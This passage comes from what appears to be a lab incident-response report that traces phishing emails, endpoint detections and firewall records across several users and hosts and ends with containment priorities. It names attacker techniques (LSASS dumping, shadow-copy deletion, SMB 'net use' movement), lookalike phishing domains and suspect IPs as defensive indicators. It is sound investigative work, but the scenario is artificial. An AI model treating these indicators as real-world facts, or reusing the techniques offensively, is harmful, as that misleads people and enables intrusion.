- **Priya message:** Message ID `c1a2b3d4-phsh-0007-bbbb-000000000007` was sent from `hr-payroll@pkwork-hr-portal.xyz` to `psharma@pkwork.onmicrosoft.com`, with subject `HR: Your October pay stub is ready for review`, attachment `October-PayStub-2026.pdf`, verdict `Phishing`, confidence 94, and action `Allow`.
- **Common context:** Both records used source IP `185.220.101.55`, displayed `TimeGenerated = Dec 5, 2026 7:14:17 PM`, and recorded SPF Fail, DKIM None, and DMARC Fail.
- **Recipient finding:** Mirage was not the only recipient in this result set. The same suspicious sender domain targeted both Mirage and Priya Sharma.
- **Campaign assessment:** The records support a multi-recipient HR-themed phishing cluster, with distinct message IDs, sender local-parts, lures, and attachments. They were distinct messages, not duplicate records.
- **Second-wave qualification:** Calling this a second wave is a reasonable analytical description only with caution. Shared timestamps and unresolved timestamp semantics do not establish its operational timing relative to earlier pkwork-hr.com messages.
- **Delivery/outcome limitation:** `Allow` actions and high-confidence phishing verdicts support delivery-control concern, not message opening, attachment execution, credential entry, account compromise, or endpoint infection.
- **Causation limitation:** Neither message was shown to deliver report.exe or cause activity on win11a or win11d. The benefits spreadsheet and payroll PDF remain unexecuted evidence references.
- **Infrastructure correlation:** Source `185.220.101.55` also appeared in the allowed CEO SharePoint phishing message and the AWS encoded user-data command. This is a correlation point, not proof of a common operator or real-world attribution.
- **Scope impact:** Phishing targeting extends beyond Mirage to Priya Sharma. CEO targeting remains associated with different domains and lures and should not automatically be merged into this cluster.
- **Next step:** Search scoped evidence sources for `jliu` and then examine endpoint/host activity without assuming the guide's server-side findings.
- **Screenshot:** `evidence/screenshots/P4-E02-hr-portal-phishing-messages.png`.

### P4-E03 — Cross-source evidence map for `jliu` (Q66)

- **Observed result:** Four source tables returned matches: `SecurityAlert` 14, `CrowdStrikeDetections` 13, `OktaV2_CL` 2, and `MailGuard365_Threats_CL` 2.
- **Arithmetic total:** 31 record matches, not 31 unique events. Alerts may overlap with endpoint detections, and identity context has not yet been established for every match.
- **Okta reconciliation:** The two Okta matches are consistent with Q47's policy-evaluation and authentication-via-MFA records for `jliu`. Those records alone did not establish maliciousness.
- **New investigation requirement:** Thirteen CrowdStrike records and fourteen SecurityAlert records require review for hostnames, users, behavior, commands, outcomes, dispositions, and source overlap.
- **Guide hypotheses:** srv-dc01, srv-file01, credential dumping, lateral movement, ransomware-related behavior, detection gaps, and account compromise remain unconfirmed until supported by actual records.
- **Absent-table limitation:** No matches were returned from CommonSecurityLog, AWSCloudTrail, GCPAuditLogs, or SEG_MailGuard_CL for the literal string under current scope. This does not rule out activity under other identifiers.
- **Next step:** Inspect the thirteen CrowdStrike records using confirmed fields, including `HostInfo.hostname`, `Cmdline`, `PatternDispositionDescription`, and `Status`.
- **Screenshot:** `evidence/screenshots/P4-E03-jliu-source-map.png`.

### P4-E04 — `jliu` endpoint detections across three hosts (Q67)

- **Observed result:** Thirteen CrowdStrike detections were returned across `it-ws01` / `10.0.1.53` (8), `srv-file01` / `10.0.0.20` (4), and `srv-dc01` / `10.0.0.10` (1).
- **it-ws01 activity:** Two report.exe execution detections, four xcopy document-collection/staging detections, and two LSASS credential-dumping detections. Statuses were new or in_progress; outcomes included Detected, Killed Process, Blocked and Killed, and Not Actioned.
- **it-ws01 assessment:** The host and jliu user context are high-priority suspected-compromise scope. Successful credential recovery, document copying/exfiltration, report.exe objectives, and uniqueness of repeated detections remain unconfirmed.
- **srv-file01 activity:** One true_positive LSASS-dumping detection was Killed Process. One shadow-copy deletion detection and two SMB lateral-movement detections were false_positive-dispositioned, with Killed Process or Blocked and Killed outcomes.
- **srv-file01 assessment:** The true_positive credential-access record makes the host high priority for validation. The false-positive records are not confirmed attacker actions.
- **srv-dc01 activity:** One vssadmin shadow-copy deletion command was Blocked and Killed and dispositioned false_positive.
- **srv-dc01 assessment:** The domain controller requires careful contextual review because of its importance, but compromise, shadow-copy deletion, and ransomware impact are not established.
- **Host-transition limitation:** Displayed FirstBehavior values move among the three hosts, but no validated source/destination relationship, successful remote session, causal link, or common operator was returned. The `net use` records used `\\target` and were false_positive.
- **Lateral-movement conclusion:** Multi-host detections are confirmed as telemetry; successful host-to-host lateral movement is not established.
- **Ransomware conclusion:** Shadow-copy commands support recovery-inhibition/ransomware-preparation concern, not completed deletion, encryption, ransom deployment, or impact. Both relevant records were false_positive and blocked/killed.
- **Mirage comparison:** Shared report.exe, LSASS, xcopy, and vssadmin patterns support common-tooling or lab-pattern hypotheses, not proof of the same attacker. Jliu's result set includes more hosts and SMB detections, with different dispositions.
- **Detection-gap limitation:** Q67 alone does not prove automated detections missed these behaviors. The 14 SecurityAlert records must be compared before claiming a detection gap.
- **Timestamp limitation:** FirstBehavior provides only a provisional endpoint-only ordering. TimeGenerated is Dec 5, 2026 7:18:31 PM for all records, and earlier timestamp conflicts remain unresolved.
- **Next step:** Inspect the fourteen SecurityAlert records containing jliu and correlate them with the thirteen endpoint detections by host, behavior, identifiers, and timestamps.
- **Screenshot:** `evidence/screenshots/P4-E04-jliu-endpoint-detections.png`.

### P4-E05 — `jliu` SecurityAlert coverage and qualified detection-gap assessment (Q68)

- **Observed result:** Fourteen SecurityAlert rows were returned: six direct CrowdStrike-themed alerts, two custom Stage 2 execution alerts, four custom Stage 3 credential-dumping alert versions, and two custom Stage 10 phishing alerts.
- **Alert-version deduplication:** Custom Stage 3 alerts appeared twice per host with the same SystemAlertId, VendorOriginalId, and IncidentId 52707 but different processing times/statuses. Each pair was treated as two versions of one alert identity, not independent attacks.
- **Direct alert coverage:** Six direct alerts covered execution and LSASS activity on it-ws01; LSASS, SMB lateral movement, and ransomware behavior on srv-file01; and ransomware behavior on srv-dc01.
- **Q67 correlation:** Alert comparisons used host, account, behavior, and classification. Original CrowdStrike behavior IDs were not returned for exact record-level joins.
- **Collection coverage candidate:** Four xcopy document-collection detections on it-ws01 had no explicit corresponding collection alert among the 14 jliu-containing SecurityAlert records.
- **Detection-gap conclusion:** The evidence supports a candidate collection-alert coverage or triage gap requiring validation, not a conclusion that automated detections missed the entire jliu chain. CrowdStrike telemetry itself was present.
- **Gap limitations:** Host-only alerts, other analytics, alert aggregation, unseen fields, and current portal coverage could affect the apparent absence. Repeated detections do not necessarily require repeated alerts.
- **Ransomware qualification:** Direct Ransomware Behavior alerts corresponded to shadow-copy detections that were Blocked and Killed and false_positive-dispositioned. They do not establish completed deletion, encryption, ransom activity, or domain-controller compromise.
- **Lateral-movement qualification:** The SMB alert covered two false_positive-dispositioned detections with stopped outcomes and did not establish successful lateral movement.
- **Automation strengths:** Incident 52697 grouped six direct alerts across three hosts, and Incident 52707 grouped credential-access alerts across it-ws01 and srv-file01. Analytics surfaced meaningful multi-host and true-positive credential-access concerns.
- **Correlation-overbreadth concern:** Incident 52702 linked phishing and execution activity involving Mirage, jliu, and previously reviewed CEO entities. This is an investigative association, not proof of one campaign, attacker, or causal path.
- **Entity-IP limitation:** Direct alerts included external IPs 162.110.174.216, 167.236.57.104, and 188.21.237.101. These were entity observations, not confirmed C2, attacker-owned infrastructure, or block recommendations.
- **Compromised-entity limitation:** Alert Compromised roles did not override underlying false_positive dispositions or prove account/host compromise.
- **Timestamp/workflow limitation:** October alert StartTime values, December processing values, and June FirstBehavior values remain unreconciled. New/Resolved statuses do not establish active attack, remediation, or false-positive status.
- **Next step:** Inspect the two jliu email records to identify actual phishing lures, infrastructure, actions, and possible relationship to the Mirage and CEO email clusters.
- **Screenshot:** `evidence/screenshots/P4-E05-jliu-security-alerts.png`.

### P4-E06 — `jliu` phishing exposure and infrastructure comparison (Q69)

- **Observed result:** Two distinct allowed phishing-classified emails targeted `jliu@pkwork.onmicrosoft.com`. Both displayed TimeGenerated Dec 5, 2026 7:14:17 PM, SPF Fail, DKIM None, and DMARC Fail.
- **Identity-verification lure:** Message ID `c1a2b3d4-phsh-0004-bbbb-000000000004` came from `no-reply@0ffice365-security.xyz`, source `91.219.236.100`, with subject `Action Required: Verify your identity immediately`, attachment `identity-verification.html`, verdict Phishing 88, action Allow, and verification/login URLs on the lookalike domain.
- **SharePoint lure:** Message ID `c1a2b3d4-phsh-0009-bbbb-000000000009` came from `sharepoint-notify@sh4repoint-pkwork.xyz`, source `185.220.101.55`, with subject `SharePoint: IT infrastructure audit report has been shared`, attachment `IT-Audit-Report-Q4.xlsx`, verdict Phishing 89, action Allow, and an audit-report download URL.
- **Hash limitation:** The HTML attachment's SHA-256 is the known empty-input hash and remains a lab artifact, not a reliable payload fingerprint.
- **Exposure assessment:** Direct phishing targeting and delivery-control concern are established. Message opening, URL interaction, attachment execution, credential entry, and account compromise are not.
- **Credential-lure interpretation:** The identity-verification content is consistent with a credential-harvesting lure, but credential theft was not established.
- **Infrastructure correlation:** `91.219.236.100` also appeared in CEO phishing and failed/denied eve.hacker cloud activity. `185.220.101.55` also appeared in CEO/HR phishing and the AWS encoded user-data command. These are correlation points, not common-operator or attribution proof.
- **SharePoint cluster:** The same sh4repoint-pkwork.xyz domain targeted jliu and the CEO with distinct lures, attachments, and URLs. Shared infrastructure does not establish common payload, user interaction, or campaign ownership.
- **Incident-grouping assessment:** Multiple distinct phishing paths are visible: pkwork-hr.com, pkwork-hr-portal.xyz, 0ffice365-security.xyz, and sh4repoint-pkwork.xyz. Recurring infrastructure and similar techniques justify linked investigation, but one campaign or attacker is not proven. Separate attack paths/sub-incidents should remain explicit.
- **jliu endpoint relationship:** Neither email was shown to deliver report.exe or cause detections on it-ws01, srv-file01, or srv-dc01. High-priority endpoint suspicion remains based on Q67, not assumed email causality.
- **Next step:** Perform host-scoped completeness checks for it-ws01, srv-file01, and srv-dc01 to determine whether the jliu identity search missed other detections or actors.
- **Screenshot:** `evidence/screenshots/P4-E06-jliu-phishing-messages.png`.

### P4-E07 — Host-scoped completeness check for the `jliu` path (Q70)

- **Observed result:** Thirteen detections were returned across it-ws01 (8), srv-file01 (4), and srv-dc01 (1).
- **Deduplication:** DetectionId values matched the thirteen Q67 records. No additional detections, usernames, tactics, C2 records, or validated host-transition evidence were identified.
- **it-ws01 coverage:** Two report.exe execution detections, four xcopy collection detections, and two LSASS credential-access detections. It remains a high-priority suspected-compromise endpoint.
- **srv-file01 coverage:** One true_positive LSASS detection, one false_positive shadow-copy detection, and two false_positive SMB detections. It remains a high-priority validation target, with non-credential activity uncertain.
- **srv-dc01 coverage:** One false_positive shadow-copy detection with Blocked and Killed outcome. Compromise and ransomware impact remain unestablished.
- **Completeness limitation:** The result covers visible CrowdStrike detections under current portal scope, not all possible process, authentication, network, or historical activity.
- **Next step:** Check firewall/network telemetry for the three host IPs to identify additional infrastructure, outbound volume, or evidence supporting or refuting host-to-host movement.
- **Screenshot:** `evidence/screenshots/P4-E07-jliu-host-completeness.png`.

### P4-E08 — No matching firewall source records for the `jliu` host IPs (Q71)

- **Query:** `CommonSecurityLog` filtered to source IPs `10.0.1.53`, `10.0.0.20`, and `10.0.0.10`, summarized by destination, port, and device action.
- **Observed result:** Zero rows were returned under the current portal scope.
- **Meaning:** No firewall source records, sent-byte totals, additional C2 destinations, or host-to-host network corroboration were available for the three recorded host IPs.
- **Evidence limitation:** This does not prove absence of network activity, lateral movement, payload execution, or exfiltration. Firewall coverage, routing, addressing, and temporal coverage remain unvalidated.
- **it-ws01 assessment:** Remains a high-priority suspected-compromise endpoint based on eight execution, collection, and credential-access detections. Network transfer outcomes remain unknown.
- **srv-file01 assessment:** Remains a high-priority validation target because of the true-positive credential-access detection. False-positive-dispositioned SMB/impact records and the zero-row firewall result do not establish a host transition.
- **srv-dc01 assessment:** Remains a sensitive host requiring validation, with only one false_positive-dispositioned shadow-copy detection and Blocked and Killed outcome. Compromise is not established.
- **Exfiltration assessment:** Unknown for the jliu path; the zero-row result is not evidence that no exfiltration occurred.
- **Next step:** Perform a final scoped host/IP source check across other evidence tables, then consolidate the jliu findings, incident-grouping assessment, and response priorities.

### P4-E09 — Cross-source host/IP map and new firewall reference (Q72)

- **Observed result:** Three tables returned matches: `CrowdStrikeDetections` 13, `SecurityAlert` 12, and `CommonSecurityLog` 1.
- **CrowdStrike reconciliation:** The 13 matches are consistent with Q67/Q70's host-scoped detections.
- **SecurityAlert reconciliation:** The 12 matches are consistent with endpoint-related alerts from Q68; the two jliu phishing alerts did not contain these host identifiers.
- **New evidence requirement:** One CommonSecurityLog record requires field-level inspection before the jliu network assessment can be closed.
- **Q71 reconciliation:** Q71 found zero records where these IPs were SourceIP. Q72 searched all fields, so the new record could involve a destination, hostname, message, or another source host.
- **Interpretation limitation:** The single record is not yet evidence of lateral movement, C2, exfiltration, or compromise. Its source, destination, action, port, activity, message, and sent bytes must be examined.
- **Next step:** Return the full CommonSecurityLog record matching the three host identifiers.

### P4-E10 — Denied connection from `win11a` to `it-ws01` (Q73)

- **Evidence source:** One `CommonSecurityLog` traffic record matching the `jliu`-associated host/IP search.
- **Observed source:** `win11a` / `10.0.1.50`, with source user `mirage@pkwork.onmicrosoft.com`.
- **Observed destination:** `10.0.1.53`, the recorded local IP of `it-ws01`, on TCP destination port 615.
- **Observed action/outcome:** `DeviceAction = deny`, action text `drop`, with additional state text `incomplete` and `aged-out`.
- **Network context:** Direction `inbound`, source/destination zones `trust`/`trust`, rule name `Allow-Internal`, session ID `699248935`, source port 62038, and packet counters received 293 / sent 213.
- **Timestamps:** `TimeGenerated = Dec 5, 2026 7:17:50 PM`; another displayed event timestamp was `Oct 2, 2026 12:40:11 PM`. These fields remain separate and unreconciled.
- **Sent volume:** `SentBytes = 0` was displayed for this record.
- **Assessment:** The record provides a direct network-level relationship between the Mirage-associated win11a path and the jliu-associated it-ws01 path. It supports linked investigation and expanded scoping.
- **Connection limitation:** The connection was denied. The record does not establish a successful connection, authentication, remote execution, credential use, file access, data transfer, or successful lateral movement.
- **Service limitation:** TCP port 615 was not identified as SMB or another specific service. The record must not be presented as corroboration of the separate false_positive-dispositioned `net use \\target\C$` detections without further evidence.
- **Packet/byte limitation:** Packet counters and `SentBytes = 0` describe this firewall record only; they do not prove application-level success or failure beyond the recorded deny outcome.
- **Rule-name limitation:** The `Allow-Internal` rule name does not override the recorded deny/drop outcome.
- **Attribution limitation:** The record does not establish that jliu initiated or authorized the connection, that win11a caused the it-ws01 detections, or that one operator controlled both paths.
- **Exfiltration assessment:** Unchanged. This denied internal attempt provides no evidence of successful data transfer or exfiltrated content.
- **Next step:** Consolidate the jliu hunt and assess whether Mirage, jliu, and CEO activity should remain one incident or be documented as linked but distinct attack paths.
- **Screenshot:** `evidence/screenshots/P4-E10-win11a-to-itws01-denied-connection.png`.

## Part 4 consolidated `jliu` and incident-grouping assessment

### `jliu` findings

- Two allowed phishing-classified messages targeted jliu using 0ffice365-security.xyz and sh4repoint-pkwork.xyz. Exposure is established; interaction, credential entry, and payload execution are not.
- Thirteen CrowdStrike detections were confirmed across it-ws01 (8), srv-file01 (4), and srv-dc01 (1). Host-scoped review found no additional detections or usernames.
- it-ws01 is a high-priority suspected-compromise endpoint based on report.exe, xcopy collection, and LSASS-dumping detections.
- srv-file01 is a high-priority validation target because of one true_positive LSASS detection. Its shadow-copy and SMB detections were false_positive-dispositioned.
- srv-dc01 remains a sensitive validation target, with one false_positive shadow-copy detection and Blocked and Killed outcome. Compromise and ransomware impact are not established.
- A denied TCP connection from win11a / mirage to it-ws01:615 provides a direct network relationship between the Mirage and jliu paths. Successful connection, authentication, data transfer, and lateral movement remain unconfirmed.
- Sorted FirstBehavior host transitions do not constitute a validated host-to-host attack path.

### Detection and alert assessment

Automated analytics did surface execution, credential-access, lateral-movement, ransomware-behavior, and multi-host alerts. The broad claim that jliu activity was entirely missed is therefore unsupported by the observed alerts.

The defensible candidate gap is limited: four xcopy collection detections on it-ws01 had no explicit corresponding collection alert among the 14 jliu-containing SecurityAlert records. This may represent an alert-coverage or triage gap, but host-only alerts, aggregation, other analytics, and current portal coverage require validation. The underlying endpoint telemetry was present.

### Incident-grouping recommendation

Retain one investigation case for operational coordination, but document separate attack paths rather than asserting one proven campaign:

1. Mirage / win11a / identity and cloud abuse — primary path.
2. jliu / it-ws01 / srv-file01 / srv-dc01 — linked multi-host path with independent endpoint evidence.
3. CEO / win11b / mailbox — high-priority related path with distinct phishing lures and direct Okta targeting.
4. psharma / win11d — targeted path with uncertain endpoint compromise.
5. eve.hacker denied/failed attempts — separate suspicious thread with infrastructure correlations but no established causal link.

The unified case is supported by recurring infrastructure, similar tooling, alert relationships, and the denied win11a-to-it-ws01 connection. Separate paths remain necessary because email infrastructure and lures differ, endpoint outcomes/confidence vary, timestamp semantics conflict, and no complete causal chain or common human operator has been established.

### Confidence and unresolved questions

- **Confirmed telemetry:** phishing targeting, multi-host detections, true-positive LSASS records, false-positive dispositions on SMB/shadow-copy records, alert coverage, and the denied win11a-to-it-ws01 connection.
- **Likely:** it-ws01 is an additional affected endpoint; srv-file01 warrants urgent credential-access validation; collection activity may need improved alert/triage coverage.
- **Unknown:** successful lateral movement, ransomware impact, credential recovery/use, jliu-path exfiltration, a single campaign/operator, and the complete cross-source chronology.

No containment, account, endpoint, network, cloud, email, or logging changes were performed during this read-only investigation.

## Final incident-response recommendations and automation boundaries

### Top three immediate priorities

1. **Contain the highest-confidence endpoint and identity paths.**
   - Prioritize containment evaluation for win11a and it-ws01, with win11b as a high-priority suspected-affected endpoint.
   - Review and, where current compromise is confirmed, revoke/reset Mirage access and associated sessions/credentials across Okta, AWS, and GCP.
   - Preserve evidence before destructive actions.
   - Justification: extensive win11a detections and C2-associated outbound volume; it-ws01 execution/collection/true-positive credential-access activity; win11b report.exe/collection/tampering detections; Mirage identity and cloud abuse.
   - Risks: business disruption, evidence loss, reduced attacker visibility, and over-containment based on disputed classifications. Do not automatically isolate win11d or srv-dc01 solely on false_positive-dispositioned detections.

2. **Validate and remove unauthorized cloud persistence, then restore effective controls.**
   - Review AWS backdoor-svc and GCP backdoor-svc-gcp, their credentials, privileges, and subsequent use.
   - Validate AdministratorAccess and TokenCreator outcomes before treating them as applied.
   - Review broad ingress, GPU instances/workloads, Okta token/privilege/MFA changes, and CloudTrail/GCP logging changes.
   - Justification: backdoor identity/credential metadata, successful backdoor AWS console access, GCP Owner binding, broad ingress and compute activity, and logging-change requests.
   - Risks: forensic loss, legitimate workload outages, production firewall/IAM impact, and assuming empty-response requests succeeded. Validate current state and ownership first.

3. **Protect potentially affected data and complete victim validation.**
   - Validate AWS/GCP object-access outcomes and sensitivity with authorized owners without unnecessarily opening files.
   - Assess financial, employee, and production-credential exposure; rotate credentials only where authorized risk assessment justifies it.
   - Review phishing interaction for mirage, jliu, psharma, and ceo; validate srv-file01 credential-access activity and uncertain srv-dc01/win11d detections.
   - Justification: sensitive-looking cloud object reads, endpoint collection, phishing exposure, MFA targeting, and true-positive LSASS records.
   - Risks: unnecessary rotation, privacy impact, inappropriate notification, and missing other victims. Do not claim specific files were exfiltrated without transfer evidence.

### Urgency and validation distinctions

- **Urgent:** win11a, it-ws01, Mirage access, win11b review, actual backdoor identities/credentials, active C2 risk, evidence preservation, and srv-file01 credential-access validation.
- **Validate first:** false_positive-dispositioned activity, deployment workflows, cloud requests without response evidence, exact exfiltration content, notification scope, and single-campaign attribution.

### Automation boundaries

- **Lower-risk automation:** enrichment, telemetry collection, deduplication, evidence preservation, ticketing, analyst notification, and recommended-action generation.
- **Human approval required:** device isolation, identity disable/reset, credential revocation, cloud-account deletion, production firewall changes, instance termination, logging changes, uncertain infrastructure blocking, and external/regulatory notification.
- Human review is mandatory where actions could disrupt production, destroy evidence, affect multiple users, or depend on disputed classifications and incomplete outcomes.

These are response recommendations only. No containment, remediation, account, endpoint, network, cloud, email, or logging changes were performed during this read-only investigation.
